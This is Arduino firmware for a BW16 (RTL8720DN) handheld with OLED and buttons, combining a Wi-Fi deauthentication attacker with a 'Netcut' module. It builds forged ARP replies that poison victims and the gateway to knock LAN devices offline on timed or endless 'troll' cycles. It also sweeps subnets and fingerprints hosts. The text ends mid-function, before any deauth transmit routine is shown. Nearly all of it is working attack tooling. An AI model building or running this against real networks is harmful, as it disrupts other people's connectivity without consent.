/*
 *  BW16 (RTL8720DN) Deauther + Netcut - 3 TOMBOL + BOOT = BACK
 *  OLED 128x64 (SH1106), semua tombol aktif LOW (pull-up external)
 *
 *  PA15 = UP     PA14 = DOWN     PA12 = SEL
 *  PA7  = BOOT (back)
 *
 *  UP/DOWN  = navigasi
 *  SEL      = pilih / tandai ; TAHAN di daftar target = mulai deauth
 *  BOOT     = kembali
 */

#include <Arduino.h>
#include <SPI.h>
#ifndef SPI_MODE0
#define SPI_MODE0 0x00
#define SPI_MODE1 0x01
#define SPI_MODE2 0x02
#define SPI_MODE3 0x03
#endif
#include <Wire.h>
#include <U8g2lib.h>
#include <vector>
#include "wifi_conf.h"
#include "wifi_drv.h"
#include "wifi_cust_tx.h"
#include "WiFi.h"

/* === NETCUT === */
#include <WiFiUdp.h>
#include <WiFiClient.h>
#include "lwip/etharp.h"
#include "lwip/netif.h"
#include "lwip/ip_addr.h"

#define WIFI_SSID ""
#define WIFI_PASS ""
#define DEV_MAX    40
#define NAME_WAIT  260
#define HTTP_MAX   12

struct Device {
  IPAddress ip;
  uint8_t   mac[6];
  char      name[24];
  bool      cut;
  uint32_t  cutUntil;
  uint32_t  nextArp;
};

std::vector<Device> devices;
WiFiUDP   udp;
int       devCursor = 0, devTop = 0;
String    pendingSSID;
String    pw;
uint8_t   chPos = 1;
bool      pickMode = false;

uint8_t   myMac[6];
uint8_t   gwMac[6];
IPAddress gwIP;
bool      gwOk = false;
uint8_t   connCh = 1;

uint16_t dbgArp = 0, dbgNb = 0, dbgLlm = 0, dbgMdns = 0, dbgHttp = 0;

const uint16_t TROLLS[] = { 10, 30, 60, 120, 300, 0 };
const uint8_t  TROLL_N  = sizeof(TROLLS) / sizeof(TROLLS[0]);
uint8_t trollIdx = 1;

const char CHARSET[] =
  " abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+.,:;?/";
const uint8_t CHARSET_N = sizeof(CHARSET) - 1;

String ipStr(const IPAddress &ip) {
  return String(ip[0]) + "." + String(ip[1]) + "." + String(ip[2]) + "." + String(ip[3]);
}

String trollTag() {
  uint16_t v = TROLLS[trollIdx];
  if (!v) return "INF";
  if (v < 60) return String(v) + "s";
  return String(v / 60) + "m";
}

/* lwIP 2.0.2: ip_addr_t -> ip4_addr_t */
IPAddress netifIP(struct netif *n) {
  const ip4_addr_t *a = ip_2_ip4(&n->ip_addr);
  return IPAddress(ip4_addr1(a), ip4_addr2(a), ip4_addr3(a), ip4_addr4(a));
}
/* === /NETCUT === */

#define BTN_UP   PA15
#define BTN_DOWN PA14
#define BTN_SEL  PA12
#define BTN_BACK PA7

#define USE_BOOT_BACK 1

#define BTN_SEL_LONG 0x100
#define BTN_BACK_EV  0x101

#define BURST      10
#define MAX_LIST   64
#define ROWS       4
#define DEBOUNCE   2
#define HOLD_MS    600
#define REP_DELAY  420
#define REP_RATE   140

U8G2_SH1106_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, U8X8_PIN_NONE);

struct Target {
  String  ssid;
  uint8_t bssid[6];
  int16_t rssi;
  uint8_t ch;
};

enum Screen { SCR_SPLASH, SCR_MENU, SCR_SCAN, SCR_LIST, SCR_ATTACK, SCR_INFO, SCR_NOAP,
              SCR_NC, SCR_PASS, SCR_CONN, SCR_DEVSCAN, SCR_DEVLIST };
enum Band   { BAND_ALL, BAND_24, BAND_5 };

Screen scr  = SCR_SPLASH;
Band   band = BAND_ALL;

std::vector<Target>  targets;
std::vector<uint8_t> view;
std::vector<uint8_t> attackList;
std::vector<bool>    marked;

int      cursor = 0, top = 0;
uint8_t  curIdx = 0;
uint8_t  rsnPos = 1;
bool     running = false;
uint32_t packets = 0;
volatile bool scanDone = false;

const uint8_t REASONS[] = { 1, 2, 3, 7, 8 };
const uint8_t RSN_CNT   = sizeof(REASONS);

const char* BCAST = "\xFF\xFF\xFF\xFF\xFF\xFF";

/* ---------------- Tombol ---------------- */
struct Btn {
  uint8_t  pin;
  bool     raw;
  bool     stable;
  uint8_t  cnt;
  uint32_t downAt;
  uint32_t nextRep;
  bool     longSent;
  bool     tap;
  bool     longEv;

  Btn(uint8_t p)
    : pin(p), raw(true), stable(true), cnt(0),
      downAt(0), nextRep(0), longSent(false), tap(false), longEv(false) {}
};

Btn btns[4] = { Btn(BTN_UP), Btn(BTN_DOWN), Btn(BTN_SEL), Btn(BTN_BACK) };
enum { K_UP, K_DOWN, K_SEL, K_BACK };
const uint8_t NB = 4;

void pollButtons() {
  uint32_t now = millis();
  for (uint8_t i = 0; i < NB; i++) {
    Btn &b = btns[i];
    bool s = digitalRead(b.pin);

    if (s != b.raw) { b.raw = s; b.cnt = 0; }
    else if (b.cnt < 8) b.cnt++;

    if (b.cnt >= DEBOUNCE && s != b.stable) {
      b.stable = s;
      if (!s) {
        b.downAt   = now;
        b.longSent = false;
        b.nextRep  = now + REP_DELAY;
      } else if (!b.longSent) {
        b.tap = true;
      }
    }

    if (i == K_SEL && !b.stable && !b.longSent && now - b.downAt >= HOLD_MS) {
      b.longSent = true;
      b.longEv   = true;
    }
  }
}

int readButtons() {
  pollButtons();
  uint32_t now = millis();

  if (btns[K_SEL].longEv) { btns[K_SEL].longEv = false; return BTN_SEL_LONG; }
  if (btns[K_SEL].tap)    { btns[K_SEL].tap = false;    return BTN_SEL; }
  if (btns[K_BACK].tap)   { btns[K_BACK].tap = false;   return BTN_BACK_EV; }

  for (uint8_t i = 0; i < 2; i++) {
    Btn &b = btns[i];
    if (b.tap) {
      b.tap = false;
      b.nextRep = now + REP_DELAY;
      return i == K_UP ? BTN_UP : BTN_DOWN;
    }
    if (!b.stable && now >= b.nextRep) {
      b.nextRep = now + REP_RATE;
      return i == K_UP ? BTN_UP : BTN_DOWN;
    }
  }
  return 0;
}

/* ---------------- Helper ---------------- */
const char* bandTag() { return band == BAND_ALL ? "ALL" : band == BAND_24 ? "2.4G" : "5G"; }

bool inBand(uint8_t ch) {
  if (band == BAND_ALL) return true;
  if (band == BAND_24)  return ch <= 14;
  return ch > 14;
}

void buildView() {
  view.clear();
  for (size_t i = 0; i < targets.size(); i++)
    if (inBand(targets[i].ch)) view.push_back(i);
  cursor = 0; top = 0;
}

String fit(const String &s, int maxw) {
  String o = s;
  while (o.length() > 1 && u8g2.getStrWidth(o.c_str()) > maxw)
    o.remove(o.length() - 1);
  return o;
}

/* ---------------- Scan AP ---------------- */
rtw_result_t scanHandler(rtw_scan_handler_result_t *r) {
  if (r->scan_complete) { scanDone = true; return RTW_SUCCESS; }
  if (targets.size() >= MAX_LIST) return RTW_SUCCESS;

  rtw_scan_result_t *rec = &r->ap_details;
  rec->SSID.val[rec->SSID.len] = 0;

  Target t;
  t.ssid = String((const char *)rec->SSID.val);
  if (!t.ssid.length()) t.ssid = "<hidden>";
  t.rssi = rec->signal_strength;
  t.ch   = rec->channel;
  memcpy(t.bssid, rec->BSSID.octet, 6);

  for (auto &o : targets)
    if (!memcmp(o.bssid, t.bssid, 6)) return RTW_SUCCESS;

  targets.push_back(t);
  return RTW_SUCCESS;
}

/* ---------------- Gambar ---------------- */
void drawHeader(const char* title, const char* tag) {
  u8g2.drawBox(0, 0, 128, 12);
  u8g2.setDrawColor(0);
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(2, 9, title);
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(125 - u8g2.getStrWidth(tag), 9, tag);
  u8g2.setDrawColor(1);
}

void drawFooter(const String &s) {
  u8g2.drawHLine(0, 53, 128);
  u8g2.setFont(u8g2_font_4x6_tr);
  u8g2.drawStr(2, 62, s.c_str());
}

void drawBars(int x, int base, int rssi) {
  int lvl = rssi > -55 ? 5 : rssi > -65 ? 4 : rssi > -75 ? 3 : rssi > -85 ? 2 : 1;
  for (int i = 0; i < 5; i++) {
    int h = 2 + i * 2;
    if (i < lvl) u8g2.drawBox(x + i * 3, base - h, 2, h);
    else         u8g2.drawFrame(x + i * 3, base - h, 2, h);
  }
}

void drawSplash() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_helvB14_tr);
  u8g2.drawStr(14, 26, "BW16");
  u8g2.setFont(u8g2_font_7x13B_tr);
  u8g2.drawStr(14, 42, "DEAUTHER");
  u8g2.drawFrame(14, 48, 100, 4);
  u8g2.drawBox(14, 48, (millis() / 8) % 100, 4);
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(14, 62, "2.4/5G - 3KEY + BOOT");
  u8g2.sendBuffer();
}

void drawMenu() {
  u8g2.clearBuffer();
  drawHeader("DEAUTHER", bandTag());

  String items[6] = {
    "Scan Targets", "Deauth All", "Stop Attack",
    "Netcut >>", String("Band: ") + bandTag(), "Info"
  };

  u8g2.setFont(u8g2_font_6x10_tr);
  for (int i = 0; i < 6; i++) {
    int y = 24 + i * 7;
    if (i == cursor) { u8g2.drawBox(0, y - 6, 128, 8); u8g2.setDrawColor(0); }
    u8g2.drawStr(6, y, items[i].c_str());
    u8g2.setDrawColor(1);
  }
  u8g2.sendBuffer();
}

void drawScan() {
  u8g2.clearBuffer();
  drawHeader("SCANNING", bandTag());
  int cx = 64, cy = 32;
  for (int i = 0; i < 3; i++) {
    int r = ((millis() / 40) % 18) + i * 7;
    if (r < 26) u8g2.drawCircle(cx, cy, r);
  }
  u8g2.drawDisc(cx, cy, 2);
  u8g2.setFont(u8g2_font_6x10_tr);
  String s = String((int)targets.size()) + " AP";
  u8g2.drawStr((128 - u8g2.getStrWidth(s.c_str())) / 2, 60, s.c_str());
  u8g2.sendBuffer();
}

void drawList() {
  u8g2.clearBuffer();
  drawHeader(pickMode ? "PILIH AP" : "TARGETS", bandTag());
  int n = view.size();

  for (int i = 0; i < ROWS; i++) {
    int idx = top + i;
    if (idx >= n) break;
    int y = 13 + i * 10;
    bool sel = (idx == cursor);
    if (sel) { u8g2.drawBox(0, y, 128, 10); u8g2.setDrawColor(0); }

    uint8_t ti = view[idx];
    Target &t = targets[ti];

    u8g2.setFont(u8g2_font_5x7_tr);
    if (!pickMode) u8g2.drawStr(2, y + 8, marked[ti] ? "*" : " ");

    u8g2.drawFrame(8, y + 1, 17, 8);
    u8g2.drawStr(9, y + 8, t.ch > 14 ? "5G" : "2.4");

    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawStr(28, y + 8, fit(t.ssid, 72).c_str());

    drawBars(105, y + 9, t.rssi);
    u8g2.setDrawColor(1);
  }

  if (pickMode) {
    drawFooter(String(n) + " AP|SEL pilih|BOOT batal");
  } else {
    int mc = 0; for (bool b : marked) if (b) mc++;
    drawFooter(String(n) + " AP|SEL mark|hold go" + (mc ? " (" + String(mc) + ")" : ""));
  }
  u8g2.sendBuffer();
}

void drawAttack() {
  if (attackList.empty()) { scr = SCR_LIST; return; }
  Target &t = targets[attackList[curIdx]];

  u8g2.clearBuffer();
  drawHeader("DEAUTHING", bandTag());

  int t3 = (millis() / 150) % 3;
  u8g2.drawDisc(20, 33, 1);
  for (int i = 0; i < 3; i++) {
    if (i == t3) continue;
    u8g2.drawCircle(20, 33, 6 + i * 6, U8G2_DRAW_UPPER_RIGHT | U8G2_DRAW_LOWER_RIGHT);
  }

  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(48, 22, fit(t.ssid, 76).c_str());

  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(48, 33, (String("CH ") + String(t.ch)).c_str());
  u8g2.drawStr(48, 43, (String("RSN ") + String(REASONS[rsnPos])).c_str());
  u8g2.drawStr(48, 51, (String(curIdx + 1) + "/" + String(attackList.size())).c_str());

  drawFooter(String(packets) + " pkt|SEL stop|UD rsn");
  u8g2.sendBuffer();
}

void drawInfo() {
  u8g2.clearBuffer();
  drawHeader("INFO", "v8");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(4, 20, "SEL = mark / pilih");
  u8g2.drawStr(4, 30, "Tahan SEL = mulai");
  u8g2.drawStr(4, 40, "BOOT = kembali");
  u8g2.drawStr(4, 50, "Netcut di menu 4");
  drawFooter("Band di menu");
  u8g2.sendBuffer();
}

void drawNoAP() {
  u8g2.clearBuffer();
  drawHeader("SCAN", bandTag());
  u8g2.setFont(u8g2_font_7x13B_tr);
  u8g2.drawStr(24, 34, "No network");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(20, 46, "coba band lain");
  u8g2.sendBuffer();
}

/* === NETCUT: layar === */
void drawNcMenu() {
  u8g2.clearBuffer();
  String tag = trollTag();
  drawHeader("NETCUT", tag.c_str());

  String items[5] = {
    "Scan Devices", "Cut All", "Heal All",
    String("Troll: ") + trollTag(), "Back"
  };

  u8g2.setFont(u8g2_font_6x10_tr);
  for (int i = 0; i < 5; i++) {
    int y = 26 + i * 8;
    if (i == cursor) { u8g2.drawBox(0, y - 6, 128, 8); u8g2.setDrawColor(0); }
    u8g2.drawStr(6, y, items[i].c_str());
    u8g2.setDrawColor(1);
  }
  u8g2.sendBuffer();
}

void drawPass() {
  u8g2.clearBuffer();
  drawHeader("PASSWORD", "WIFI");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(2, 22, fit(pendingSSID, 122).c_str());

  String m;
  int st = pw.length() > 13 ? pw.length() - 13 : 0;
  for (int i = st; i < (int)pw.length(); i++) m += '*';
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(2, 37, m.c_str());

  int x = 2 + u8g2.getStrWidth(m.c_str());
  if (x > 116) x = 116;
  u8g2.drawBox(x, 28, 10, 12);
  u8g2.setDrawColor(0);
  char cbuf[2] = { CHARSET[chPos], 0 };
  u8g2.drawStr(x + 2, 37, cbuf);
  u8g2.setDrawColor(1);

  u8g2.setFont(u8g2_font_4x6_tr);
  u8g2.drawStr(2, 52, "SEL+ | hold SEL = connect");
  u8g2.drawStr(2, 61, "BOOT = hapus / batal");
  u8g2.sendBuffer();
}

void drawConn() {
  u8g2.clearBuffer();
  drawHeader("CONNECTING", "WIFI");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(4, 26, fit(pendingSSID, 120).c_str());
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(4, 42, WiFi.status() == WL_CONNECTED ? "OK" : "tunggu...");
  u8g2.sendBuffer();
}

int cutCount() {
  int c = 0;
  for (auto &d : devices) if (d.cut) c++;
  return c;
}

void drawDevScan() {
  u8g2.clearBuffer();
  String tag = String(dbgArp) + "/" + String(dbgNb) + "/" + String(dbgLlm) + "/" + String(dbgMdns) + "/" + String(dbgHttp);
  drawHeader("SWEEP LAN", tag.c_str());
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(4, 24, ipStr(WiFi.localIP()).c_str());
  u8g2.setFont(u8g2_font_6x10_tr);
  String s = String((int)devices.size()) + " host";
  u8g2.drawStr(4, 40, s.c_str());
  for (int i = 0; i < 3; i++) {
    int r = ((millis() / 40) % 18) + i * 7;
    if (r < 26) u8g2.drawCircle(104, 34, r);
  }
  u8g2.sendBuffer();
}

String macStr(const uint8_t *m) {
  char b[18];
  snprintf(b, sizeof(b), "%02X:%02X:%02X", m[0], m[1], m[2]);
  return String(b);
}

void drawDevList() {
  u8g2.clearBuffer();
  String tag = String(cutCount()) + " CUT";
  drawHeader("DEVICES", tag.c_str());
  int n = devices.size();

  for (int i = 0; i < ROWS; i++) {
    int idx = devTop + i;
    if (idx >= n) break;
    int y = 13 + i * 10;
    bool sel = (idx == devCursor);
    if (sel) { u8g2.drawBox(0, y, 128, 10); u8g2.setDrawColor(0); }

    u8g2.setFont(u8g2_font_5x7_tr);
    u8g2.drawStr(2, y + 8, devices[idx].cut ? "X" : ".");
    u8g2.drawStr(10, y + 8, ipStr(devices[idx].ip).c_str());

    String label;
    if (devices[idx].cut && devices[idx].cutUntil)
      label = String((devices[idx].cutUntil - millis()) / 1000) + "s";
    else if (devices[idx].name[0])
      label = devices[idx].name;
    else
      label = macStr(devices[idx].mac);
    u8g2.drawStr(74, y + 8, fit(label, 50).c_str());
    u8g2.setDrawColor(1);
  }

  drawFooter("SEL cut|hold troll|BOOT");
  u8g2.sendBuffer();
}

void drawNoDev() {
  u8g2.clearBuffer();
  drawHeader("DEVICES", "LAN");
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(6, 28, "0 host");
  u8g2.setFont(u8g2_font_5x7_tr);
  u8g2.drawStr(6, 40, "isolasi client?");
  u8g2.drawStr(6, 50, "atau salah subnet");
  u8g2.sendBuffer();
  delay(1600);
}
/* === /NETCUT === */

/* === NETCUT: ARP === */
void sendArp(const uint8_t *dst, const uint8_t *sha, IPAddress spa,
             const uint8_t *tha, IPAddress tpa) {
  uint8_t f[42];
  memcpy(f, dst, 6);
  memcpy(f + 6, sha, 6);
  f[12] = 0x08; f[13] = 0x06;
  f[14] = 0x00; f[15] = 0x01;
  f[16] = 0x08; f[17] = 0x00;
  f[18] = 6;    f[19] = 4;
  f[20] = 0x00; f[21] = 0x02;
  memcpy(f + 22, sha, 6);
  f[28] = spa[0]; f[29] = spa[1]; f[30] = spa[2]; f[31] = spa[3];
  memcpy(f + 32, tha, 6);
  f[38] = tpa[0]; f[39] = tpa[1]; f[40] = tpa[2]; f[41] = tpa[3];
  wifi_tx_raw_frame(f, 42);
}

void poisonDevice(Device &d) {
  sendArp(d.mac, myMac, gwIP, d.mac, d.ip);
  if (gwOk) sendArp(gwMac, myMac, d.ip, gwMac, gwIP);
}

void healDevice(Device &d) {
  if (!d.cut) return;
  for (int k = 0; k < 4; k++) {
    if (gwOk) {
      sendArp(d.mac, gwMac, gwIP, d.mac, d.ip);
      sendArp(gwMac, d.mac, d.ip, gwMac, gwIP);
    } else {
      sendArp(d.mac, myMac, gwIP, d.mac, d.ip);
    }
    delay(12);
  }
  d.cut = false;
  d.cutUntil = 0;
}

void cutDevice(Device &d) {
  uint16_t v = TROLLS[trollIdx];
  d.cut = true;
  d.cutUntil = v ? millis() + (uint32_t)v * 1000UL : 0;
  d.nextArp = 0;
  poisonDevice(d);
}

void healAll() {
  for (auto &d : devices) healDevice(d);
}

void cutAll() {
  for (auto &d : devices) {
    if (!d.cut) cutDevice(d);
  }
}

void arpTick() {
  if (running) return;                 // biar deauth tidak kalah channel
  if (devices.empty() || WiFi.status() != WL_CONNECTED) return;
  if (!gwOk || gwIP[0] == 0) return;

  uint32_t now = millis();
  int cnt = cutCount();
  if (!cnt) return;
  uint32_t iv = cnt > 12 ? 60 : cnt > 6 ? 100 : 150;

  for (auto &d : devices) {
    if (!d.cut) continue;
    if (d.cutUntil && (int32_t)(now - d.cutUntil) >= 0) { healDevice(d); continue; }
    if ((int32_t)(now - d.nextArp) >= 0) {
      d.nextArp = now + iv;
      poisonDevice(d);
    }
  }
}
/* === /NETCUT === */

/* === NETCUT: nama device === */
void sendNbstat(IPAddress ip) {
  uint8_t q[56];
  uint8_t p = 0;
  q[p++] = 0x12; q[p++] = 0x34;
  q[p++] = 0x00; q[p++] = 0x00;
  q[p++] = 0x00; q[p++] = 0x01;
  q[p++] = 0; q[p++] = 0; q[p++] = 0; q[p++] = 0; q[p++] = 0; q[p++] = 0;
  q[p++] = 32;
  const char *half = "CKAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
  memcpy(&q[p], half, 32); p += 32;
  q[p++] = 0x00;
  q[p++] = 0x00; q[p++] = 0x21;
  q[p++] = 0x00; q[p++] = 0x01;
  udp.beginPacket(ip, 137);
  udp.write(q, p);
  udp.endPacket();
}

void sendReverse(IPAddress ip, uint16_t port, uint16_t qclass, uint16_t tid) {
  uint8_t q[64];
  int p = 0;
  q[p++] = tid >> 8; q[p++] = tid & 0xFF;
  q[p++] = 0; q[p++] = 0;
  q[p++] = 0; q[p++] = 1;
  q[p++] = 0; q[p++] = 0; q[p++] = 0; q[p++] = 0; q[p++] = 0; q[p++] = 0;

  for (int o = 3; o >= 0; o--) {
    uint8_t v = ip[o];
    char b[4]; int l = 0;
    if (v >= 100) b[l++] = '0' + v / 100;
    if (v >= 10)  b[l++] = '0' + (v / 10) % 10;
    b[l++] = '0' + v % 10;
    q[p++] = l;
    memcpy(&q[p], b, l); p += l;
  }
  q[p++] = 7; memcpy(&q[p], "in-addr", 7); p += 7;
  q[p++] = 4; memcpy(&q[p], "arpa", 4); p += 4;
  q[p++] = 0;
  q[p++] = 0x00; q[p++] = 0x0C;
  q[p++] = qclass >> 8; q[p++] = qclass & 0xFF;

  udp.beginPacket(ip, port);
  udp.write(q, p);
  udp.endPacket();
}

bool skipName(const uint8_t *b, int n, int &i) {
  while (i < n) {
    uint8_t l = b[i];
    if (l == 0) { i++; return true; }
    if ((l & 0xC0) == 0xC0) { i += 2; return true; }
    i += l + 1;
  }
  return false;
}

bool parseNbstat(const uint8_t *b, int n, char *out, size_t outLen) {
  if (n < 57) return false;
  int qd = (b[4] << 8) | b[5];
  int i = 12;
  for (int k = 0; k < qd; k++) { if (!skipName(b, n, i)) return false; i += 4; }
  if (i < n && (b[i] & 0xC0) == 0xC0) i += 2;
  else if (!skipName(b, n, i)) return false;
  i += 8;
  if (i + 1 >= n) return false;
  uint16_t rdlen = (b[i] << 8) | b[i + 1];
  i += 2;
  if (rdlen < 19 || i >= n) return false;

  uint8_t cnt = b[i++];
  for (uint8_t k = 0; k < cnt; k++) {
    int off = i + k * 18;
    if (off + 18 > n) break;
    if (b[off + 16] & 0x80) continue;
    int len = 0;
    while (len < 15 && b[off + len] > 0x20) len++;
    if (len < 1 || (size_t)len >= outLen) continue;
    memcpy(out, &b[off], len);
    out[len] = 0;
    return true;
  }
  return false;
}

bool parseReverse(const uint8_t *b, int n, char *out, size_t outLen) {
  if (n < 12) return false;
  int qd = (b[4] << 8) | b[5];
  int an = (b[6] << 8) | b[7];
  if (an < 1) return false;
  int i = 12;
  for (int k = 0; k < qd; k++) { if (!skipName(b, n, i)) return false; i += 4; }

  for (int k = 0; k < an; k++) {
    if (!skipName(b, n, i)) return false;
    if (i + 10 > n) return false;
    uint16_t type  = (b[i] << 8) | b[i + 1];
    uint16_t rdlen = (b[i + 8] << 8) | b[i + 9];
    i += 10;
    if (i + rdlen > n) return false;

    if (type == 0x0C && rdlen > 0) {
      int j = i, len = 0;
      while (j < n && b[j] && len < (int)outLen - 2) {
        uint8_t l = b[j++];
        if ((l & 0xC0) == 0xC0) break;
        for (int x = 0; x < l && j < n && len < (int)outLen - 2; x++) out[len++] = b[j++];
        if (j < n && b[j] && len < (int)outLen - 2) out[len++] = '.';
      }
      while (len && out[len - 1] == '.') len--;
      out[len] = 0;
      if (len < 1) return false;
      if (len > 6 && !strcmp(out + len - 6, ".local")) out[len - 6] = 0;
      if (len > 4 && !strcmp(out + len - 4, ".lan"))   out[len - 4] = 0;
      return out[0] != 0;
    }
    i += rdlen;
  }
  return false;
}

String probeHTTP(IPAddress ip) {
  WiFiClient c;
  if (!c.connect(ip, 80)) return "";
  c.print("GET / HTTP/1.0\r\nHost: " + ipStr(ip) + "\r\nUser-Agent: BW16\r\n\r\n");

  String buf;
  uint32_t t0 = millis();
  while (millis() - t0 < 700 && buf.length() < 400) {
    while (c.available() && buf.length() < 400) buf += (char)c.read();
    delay(3);
  }
  c.stop();

  int s = buf.indexOf("<title>");
  if (s >= 0) {
    s += 7;
    int e = buf.indexOf("</title>", s);
    if (e > s) {
      String t = buf.substring(s, e);
      t.trim();
      if (t.length() >= 2 && t.length() <= 22) return t;
    }
  }
  int srv = buf.indexOf("Server: ");
  if (srv >= 0) {
    int e = buf.indexOf('\r', srv);
    if (e > srv) {
      String t = buf.substring(srv + 8, e);
      t.trim();
      if (t.length() >= 2 && t.length() <= 22) return t;
    }
  }
  return "";
}

bool resolveName(Device &d) {
  sendNbstat(d.ip);
  sendReverse(d.ip, 5355, 0x0001, 0x2222);
  sendReverse(d.ip, 5353, 0x8001, 0x3333);

  uint32_t t0 = millis();
  char nm[32];
  while (millis() - t0 < NAME_WAIT) {
    int sz = udp.parsePacket();
    if (sz <= 0) { delay(3); continue; }

    uint8_t b[400];
    int n = udp.read(b, sizeof(b));
    if (n <= 0) continue;
    IPAddress from = udp.remoteIP();
    uint16_t port  = udp.remotePort();
    if (!(from == d.ip)) continue;

    bool got = false;
    if (port == 137)       { got = parseNbstat(b, n, nm, sizeof(nm)); if (got) dbgNb++; }
    else if (port == 5355) { got = parseReverse(b, n, nm, sizeof(nm)); if (got) dbgLlm++; }
    else if (port == 5353) { got = parseReverse(b, n, nm, sizeof(nm)); if (got) dbgMdns++; }

    if (got && nm[0]) {
      strncpy(d.name, nm, sizeof(d.name) - 1);
      d.name[sizeof(d.name) - 1] = 0;
      return true;
    }
  }
  return false;
}
/* === /NETCUT === */

/* === NETCUT: scan === */
void harvest(IPAddress lip) {
  ip4_addr_t *ipr; struct netif *nf; struct eth_addr *eth;
  for (uint8_t i = 0; i < 32; i++) {
    if (!etharp_get_entry(i, &ipr, &nf, &eth)) break;
    if (!ipr || !eth) continue;
    IPAddress rip(ip4_addr1(ipr), ip4_addr2(ipr), ip4_addr3(ipr), ip4_addr4(ipr));
    if (rip == lip) continue;
    if (devices.size() >= DEV_MAX) return;

    bool dup = false;
    for (auto &d : devices)
      if (!memcmp(d.mac, eth->addr, 6)) { dup = true; break; }
    if (dup) continue;

    Device d;
    d.ip = rip;
    memcpy(d.mac, eth->addr, 6);
    d.name[0] = 0;
    d.cut = false;
    d.cutUntil = 0;
    d.nextArp = 0;
    devices.push_back(d);
    dbgArp++;
  }
}

struct netif *staNetif(IPAddress lip) {
  for (struct netif *n = netif_list; n; n = n->next) {
    if (netifIP(n) == lip) return n;
  }
  struct netif *n = netif_find("wlan0");
  return n ? n : netif_default;
}

bool resolveGw(struct netif *nif) {
  gwIP = WiFi.gatewayIP();
  gwOk = false;
  if (gwIP[0] == 0) return false;

  for (auto &d : devices)
    if (d.ip == gwIP) { memcpy(gwMac, d.mac, 6); gwOk = true; return true; }

  ip4_addr_t gw;
  IP4_ADDR(&gw, gwIP[0], gwIP[1], gwIP[2], gwIP[3]);
  struct eth_addr *eth; const ip4_addr_t *ipr;
  for (int k = 0; k < 12; k++) {
    if (etharp_find_addr(nif, &gw, &eth, &ipr) >= 0 && eth) {
      memcpy(gwMac, eth->addr, 6);
      gwOk = true;
      return true;
    }
    etharp_request(nif, &gw);
    delay(120);
  }
  return false;
}

void tryConnect() {
  scr = SCR_CONN;
  WiFi.disconnect();
  delay(200);

  char sbuf[33];
  strncpy(sbuf, pendingSSID.c_str(), sizeof(sbuf) - 1);
  sbuf[sizeof(sbuf) - 1] = 0;
  char pbuf[64];
  strncpy(pbuf, pw.c_str(), sizeof(pbuf) - 1);
  pbuf[sizeof(pbuf) - 1] = 0;

  WiFi.begin(sbuf, pbuf);

  uint32_t t0 = millis();
  bool ok = false;
  while (millis() - t0 < 15000) {
    if (WiFi.status() == WL_CONNECTED) { ok = true; break; }
    drawConn();
    delay(120);
  }
  delay(400);

  if (!ok) {
    u8g2.clearBuffer();
    drawHeader("CONNECT", "WIFI");
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawStr(10, 34, "GAGAL / timeout");
    u8g2.sendBuffer();
    delay(1200);
    scr = SCR_NC; cursor = 0;
  }
}

void scanDevices() {
  healAll();
  devices.clear();
  devCursor = 0; devTop = 0;
  dbgArp = dbgNb = dbgLlm = dbgMdns = dbgHttp = 0;
  gwOk = false;

  if (WiFi.status() != WL_CONNECTED) { scr = SCR_NC; return; }

  IPAddress lip = WiFi.localIP();
  if (lip[0] == 0) { scr = SCR_NC; return; }

  struct netif *nif = staNetif(lip);
  if (!nif) { scr = SCR_NC; return; }
  if (nif->hwaddr_len == 6) memcpy(myMac, nif->hwaddr, 6);

  if (connCh) wext_set_channel(WLAN0_NAME, connCh);

  scr = SCR_DEVSCAN;

  ip4_addr_t ip;
  for (int base = 1; base <= 254; base += 10) {
    for (int h = base; h < base + 10 && h <= 254; h++) {
      if (h == lip[3] || h == 255) continue;
      IP4_ADDR(&ip, lip[0], lip[1], lip[2], h);
      etharp_request(nif, &ip);
      delay(1);
    }
    uint32_t t0 = millis();
    while (millis() - t0 < 130) delay(10);
    harvest(lip);
    drawDevScan();
  }

  uint32_t t1 = millis();
  while (millis() - t1 < 700) { delay(20); }
  harvest(lip);

  resolveGw(nif);

  udp.begin(0);
  int httpBudget = HTTP_MAX;
  for (auto &d : devices) {
    if (resolveName(d)) { drawDevScan(); continue; }
    if (httpBudget > 0) {
      httpBudget--;
      String h = probeHTTP(d.ip);
      if (h.length()) {
        strncpy(d.name, h.c_str(), sizeof(d.name) - 1);
        d.name[sizeof(d.name) - 1] = 0;
        dbgHttp++;
      }
    }
    drawDevScan();
  }
  udp.stop();

  for (size_t i = 1; i < devices.size(); i++) {
    Device k = devices[i];
    int j = (int)i - 1;
    while (j >= 0 && devices[j].ip[3] > k.ip[3]) { devices[j + 1] = devices[j]; j--; }
    devices[j + 1] = k;
  }

  if (devices.empty()) { drawNoDev(); scr = SCR_NC; cursor = 0; return; }
  scr = SCR_DEVLIST;
}

void startNetScan() {
  haltAttack();
  if (WiFi.status() == WL_CONNECTED) { scanDevices(); return; }

  if (WIFI_SSID[0]) {
    pendingSSID = WIFI_SSID; pw = WIFI_PASS;
    tryConnect();
    if (WiFi.status() == WL_CONNECTED) scanDevices();
    return;
  }

  if (targets.empty()) { startScan(); pickMode = true; }
  if (view.empty()) { scr = SCR_NC; cursor = 0; return; }
  pickMode = true;
  cursor = 0; top = 0;
  scr = SCR_LIST;
}
/* === /NETCUT === */

/* ---------------- Aksi ---------------- */
void startScan() {
  targets.clear(); view.clear(); marked.clear();
  scanDone = false;
  scr = SCR_SCAN;

